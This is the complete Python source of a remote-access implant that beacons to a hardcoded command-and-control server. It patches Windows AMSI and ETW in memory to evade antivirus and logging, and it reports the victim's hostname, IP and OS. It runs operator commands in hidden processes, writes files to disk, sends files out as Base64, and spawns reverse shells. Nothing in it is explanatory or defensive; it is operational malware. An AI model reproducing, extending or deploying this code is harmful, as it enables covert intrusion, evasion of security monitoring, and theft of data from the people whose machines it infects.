import os
import sys
import time
import socket
import platform
import getpass
import base64
import binascii
import random
import requests
import ctypes
import ctypes.wintypes as wt
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

SERVER_URL = "https://c2-ex8a.onrender.com"
SLEEP_INTERVAL = 5
JITTER = 2
AGENT_ID = None
REQUEST_TIMEOUT = (5, 30)
MAX_RESULT_BYTES = 512 * 1024
MAX_UPLOAD_BYTES = 5 * 1024 * 1024
MAX_UPLOAD_B64_BYTES = ((MAX_UPLOAD_BYTES + 2) // 3) * 4
MAX_BEACON_FAILURES = 3

SESSION = None

def patch_amsi():
    try:
        amsi = ctypes.windll.LoadLibrary("amsi.dll")
        if not amsi: return
        amsi_scan = ctypes.windll.kernel32.GetProcAddress(amsi._handle, b"AmsiScanBuffer")
        if not amsi_scan: return
        patch = b"\xB8\x57\x00\x07\x80\xC3"
        old_protect = wt.DWORD(0)
        ctypes.windll.kernel32.VirtualProtect(amsi_scan, len(patch), 0x40, ctypes.byref(old_protect))
        ctypes.memmove(amsi_scan, patch, len(patch))
        ctypes.windll.kernel32.VirtualProtect(amsi_scan, len(patch), old_protect, ctypes.byref(old_protect))
    except Exception:
        pass

def patch_etw():
    try:
        ntdll = ctypes.windll.ntdll
        etw_event = ctypes.windll.kernel32.GetProcAddress(ntdll._handle, b"EtwEventWrite")
        if not etw_event: return
        patch = b"\xC3"
        old_protect = wt.DWORD(0)
        ctypes.windll.kernel32.VirtualProtect(etw_event, len(patch), 0x40, ctypes.byref(old_protect))
        ctypes.memmove(etw_event, patch, len(patch))
        ctypes.windll.kernel32.VirtualProtect(etw_event, len(patch), old_protect, ctypes.byref(old_protect))
    except Exception:
        pass

if platform.system() == "Windows":
    patch_amsi()
    patch_etw()

kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

class STARTUPINFOW(ctypes.Structure):
    _fields_ = [
        ("cb", wt.DWORD), ("lpReserved", wt.LPWSTR), ("lpDesktop", wt.LPWSTR),
        ("lpTitle", wt.LPWSTR), ("dwX", wt.DWORD), ("dwY", wt.DWORD),
        ("dwXSize", wt.DWORD), ("dwYSize", wt.DWORD),
        ("dwXCountChars", wt.DWORD), ("dwYCountChars", wt.DWORD),
        ("dwFillAttribute", wt.DWORD), ("dwFlags", wt.DWORD),
        ("wShowWindow", wt.WORD), ("cbReserved2", wt.WORD),
        ("lpReserved2", ctypes.POINTER(ctypes.c_byte)),
        ("hStdInput", wt.HANDLE), ("hStdOutput", wt.HANDLE),
        ("hStdError", wt.HANDLE),
    ]

class PROCESS_INFORMATION(ctypes.Structure):
    _fields_ = [("hProcess", wt.HANDLE), ("hThread", wt.HANDLE),
                ("dwProcessId", wt.DWORD), ("dwThreadId", wt.DWORD)]

def run_no_shell(exe_path: str, args: list) -> bytes:
    si = STARTUPINFOW()
    si.cb = ctypes.sizeof(si)
    si.dwFlags = 0x00000001 | 0x00000100
    
    hRead = wt.HANDLE()
    hWrite = wt.HANDLE()
    sa = wt.SECURITY_ATTRIBUTES()
    sa.nLength = ctypes.sizeof(sa)
    sa.bInheritHandle = True
    sa.lpSecurityDescriptor = None
    
    ctypes.windll.kernel32.CreatePipe(ctypes.byref(hRead), ctypes.byref(hWrite), ctypes.byref(sa), 0)
    ctypes.windll.kernel32.SetHandleInformation(hWrite, 1, 0)
    
    si.hStdOutput = hWrite
    si.hStdError = hWrite
    si.hStdInput = ctypes.windll.kernel32.GetStdHandle(-10)
    
    pi = PROCESS_INFORMATION()
    safe_args = " ".join([f'"{a}"' if " " in a else a for a in args])
    cmdline = ctypes.create_unicode_buffer(f'"{exe_path}" {safe_args}')
    
    ok = kernel32.CreateProcessW(
        None, cmdline, None, None, True,
        0x08000000,
        None, None, ctypes.byref(si), ctypes.byref(pi)
    )
    
    ctypes.windll.kernel32.CloseHandle(hWrite)
    
    if not ok:
        ctypes.windll.kernel32.CloseHandle(hRead)
        return b"CreateProcess failed: " + str(ctypes.get_last_error()).encode()
        
    buffer = ctypes.create_string_buffer(4096)
    bytes_read = wt.DWORD(0)
    output = b""
    
    while ctypes.windll.kernel32.ReadFile(hRead, buffer, 4096, ctypes.byref(bytes_read), None):
        if bytes_read.value == 0:
            break
        output += buffer.raw[:bytes_read.value]
        
    ctypes.windll.kernel32.WaitForSingleObject(pi.hProcess, 60000)
    ctypes.windll.kernel32.CloseHandle(hRead)
    ctypes.windll.kernel32.CloseHandle(pi.hThread)
    ctypes.windll.kernel32.CloseHandle(pi.hProcess)
    
    return output

def get_session():
    global SESSION
    if SESSION is None:
        retry_options = {
            "total": 3, "connect": 3, "read": 3,
            "backoff_factor": 0.5, "status_forcelist": (429, 500, 502, 503, 504),
        }
        try:
            retry = Retry(allowed_methods=frozenset({"GET", "POST"}), **retry_options)
        except TypeError:
            retry = Retry(method_whitelist=frozenset({"GET", "POST"}), **retry_options)
        adapter = HTTPAdapter(max_retries=retry)
        SESSION = requests.Session()
        SESSION.mount("https://", adapter)
        SESSION.mount("http://", adapter)
    return SESSION

def get_local_ip():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.connect(("8.8.8.8", 80))
        return sock.getsockname()[0]
    except OSError:
        pass
    finally:
        sock.close()

    try:
        addresses = socket.gethostbyname_ex(socket.gethostname())[2]
        if addresses:
            return addresses[0]
    except OSError:
        pass
    return "127.0.0.1"

def get_username():
    try:
        return getpass.getuser()
    except Exception:
        return os.environ.get("USERNAME") or os.environ.get("USER") or "unknown"

def truncate_output(value):
    if len(value.encode("utf-8")) <= MAX_RESULT_BYTES:
        return value
    truncated = value.encode("utf-8")[:MAX_RESULT_BYTES]
    return truncated.decode("utf-8", errors="ignore") + "\n...[output truncated]"

def register():
    global AGENT_ID
    url = f"{SERVER_URL}/api/register"
    data = {
        "hostname": socket.gethostname(),
        "ip": get_local_ip(),
        "os": f"{platform.system()} {platform.release()}"
    }
    try:
        response = get_session().post(url, json=data, timeout=REQUEST_TIMEOUT)
        if response.status_code == 200:
            AGENT_ID = response.json()["id"]
            return True
        return False
    except Exception:
        return False

def submit_result(task_id, output):
    output = truncate_output(output)
    url = f"{SERVER_URL}/api/results"
    data = {"task_id": task_id, "output": output}
    try:
        response = get_session().post(url, json=data, timeout=REQUEST_TIMEOUT)
        return response.ok
    except Exception:
        return False

def execute_task(task):
    task_id = task.get("id")
    command = task.get("command", "")
    arguments = task.get("arguments") or ""
    output = ""
    try:
        if command == "shell":
            if not arguments.strip():
                output = "Shell command is required"
            else:
                parts = arguments.split(" ", 1)
                exe = parts[0]
                rest = parts[1].split() if len(parts) > 1 else []
                output = run_no_shell(exe, rest).decode(errors="replace")
        elif command == "whoami":
            output = get_username()
        elif command == "sleep":
            global SLEEP_INTERVAL
            try:
                SLEEP_INTERVAL = max(1, int(arguments))
                output = f"Sleep interval changed to {SLEEP_INTERVAL}s"
            except (TypeError, ValueError):
                output = "Invalid sleep interval"
        elif command == "upload":
            try:
                path, content = arguments.split(" ", 1)
                if len(content) > MAX_UPLOAD_B64_BYTES:
                    output = f"Upload exceeds {MAX_UPLOAD_BYTES}-byte limit"
                else:
                    decoded = base64.b64decode(content, validate=True)
                    if len(decoded) > MAX_UPLOAD_BYTES:
                        output = f"Upload exceeds {MAX_UPLOAD_BYTES}-byte limit"
                    else:
                        with open(path, "wb") as f:
                            f.write(decoded)
                        output = f"File written to {path}"
            except ValueError:
                output = "Upload expects: <path> <base64_content>"
            except (OSError, binascii.Error) as e:
                output = f"Failed to write file: {e}"
        elif command == "download":
            try:
                path = arguments.strip()
                if not os.path.isfile(path):
                    output = "File not found"
                else:
                    with open(path, "rb") as f:
                        content = base64.b64encode(f.read()).decode("ascii")
                    if len(content) > MAX_RESULT_BYTES:
                        output = f"ERROR: file too large for result channel ({len(content)} Base64 bytes; limit {MAX_RESULT_BYTES})"
                    else:
                        output = content
            except OSError as e:
                output = f"Failed to read file: {e}"
        elif command == "reverse_shell":
            try:
                ip, port = arguments.split()
                import threading
                def run_shell(ip, port):
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    try:
                        s.connect((ip, int(port)))
                        if platform.system() == "Windows":
                            subprocess.call(["cmd.exe"], stdin=s, stdout=s, stderr=s)
                        else:
                            os.dup2(s.fileno(), 0)
                            os.dup2(s.fileno(), 1)
                            os.dup2(s.fileno(), 2)
                            subprocess.call(["/bin/sh", "-i"])
                    except Exception:
                        pass
                    finally:
                        s.close()
                
                t = threading.Thread(target=run_shell, args=(ip, port))
                t.daemon = True
                t.start()
                output = f"Reverse shell spawned to {ip}:{port}"
            except ValueError:
                output = "reverse_shell expects: <ip> <port>"
        else:
            output = f"Unknown command: {command}"
    except Exception as e:
        output = f"Error executing task: {e}"
    
    if task_id is None:
        return
    submit_result(task_id, output)

def beacon():
    url = f"{SERVER_URL}/api/beacon/{AGENT_ID}"
    try:
        response = get_session().post(url, timeout=REQUEST_TIMEOUT)
        if response.status_code == 200:
            tasks = response.json()
            if tasks:
                for task in tasks:
                    execute_task(task)
            return True
        return False
    except Exception:
        return False

def register_with_backoff():
    backoff = 1
    while AGENT_ID is None:
        if register():
            return True
        time.sleep(backoff)
        backoff = min(backoff * 2, 60)
    return True

def main():
    global AGENT_ID
    register_with_backoff()
    beacon_failures = 0
    while True:
        if beacon():
            beacon_failures = 0
        else:
            beacon_failures += 1
            if beacon_failures >= MAX_BEACON_FAILURES:
                AGENT_ID = None
                register_with_backoff()
                beacon_failures = 0
        
        sleep_time = SLEEP_INTERVAL + random.uniform(0, JITTER)
        time.sleep(sleep_time)

if __name__ == "__main__":
    main()
